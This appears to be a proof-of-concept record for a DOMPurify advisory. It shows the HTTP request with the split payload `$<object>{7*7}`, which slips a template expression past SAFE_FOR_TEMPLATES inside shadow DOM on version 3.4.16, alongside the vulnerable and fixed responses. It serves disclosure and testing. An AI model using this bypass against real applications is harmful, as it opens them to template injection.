# GHSA-cg2g-xh64-v4q7 — PoC requests that worked

Harness: `harness/` (Node 22 + jsdom 26 + `dompurify@3.4.16` / `@3.4.17`).
`POST /render` puts the form field `html` into a light-DOM child of a host
element *and* into the host's attached shadow root, then runs

```js
DOMPurify.sanitize(host, { IN_PLACE: true, SAFE_FOR_TEMPLATES: true });
```

and serializes the result as declarative shadow DOM
(`<template shadowrootmode="open">…</template>`) plus a light-DOM control div.

## Raw request (what the nuclei template sends)

```http
POST /render HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

html=%24%3Cobject%3E%7B7*7%7D
```

`%24%3Cobject%3E%7B7*7%7D` is URL-encoding of `$<object>{7*7}`.

## Equivalent `lab http` call

```
lab http POST http://127.0.0.1:<port>/render \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'html=$<object>{7*7}'
```

## Response on the vulnerable build (DOMPurify 3.4.16)

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>ssr component</title></head><body>
<div class="ssr-component"><template shadowrootmode="open">${7*7}</template></div>
<div class="light-control"> </div>
</body></html>
```

`X-DOMPurify-Version: 3.4.16`. The `<object>` separator was removed, the shadow
text fragments merged into `${7*7}` and survived; the identical light-DOM copy
was scrubbed to a single space.

## Response on the fixed build (DOMPurify 3.4.17)

```html
<div class="ssr-component"><template shadowrootmode="open"> </template></div>
<div class="light-control"> </div>
```

`X-DOMPurify-Version: 3.4.17`. Both copies scrubbed.

## Payload notes

- `$` + `<object>` + `{expr}` is the split form that works. `<object>` is not in
  DOMPurify's default tag allow-list, so it is removed with `KEEP_CONTENT`
  semantics and leaves the two text fragments adjacent.
- `${...}` is the only splittable delimiter: `TMPLIT_EXPR = /\${[\w\W]*/g`
  needs the literal `$` + `{` sequence, so neither fragment matches on its own.
  `{{`/`}}` and `<%`/`%>` fragments are each matched by `MUSTACHE_EXPR` /
  `ERB_EXPR` (`/{{[\w\W]*|^[\w\W]*}}/g`, `/<%[\w\W]*|^[\w\W]*%>/g`) on their
  own and are stripped per text node before they can be merged.
- The expression is harmless: `${7*7}` is only ever evaluated by the
  application's own template engine, never by the sanitizer.
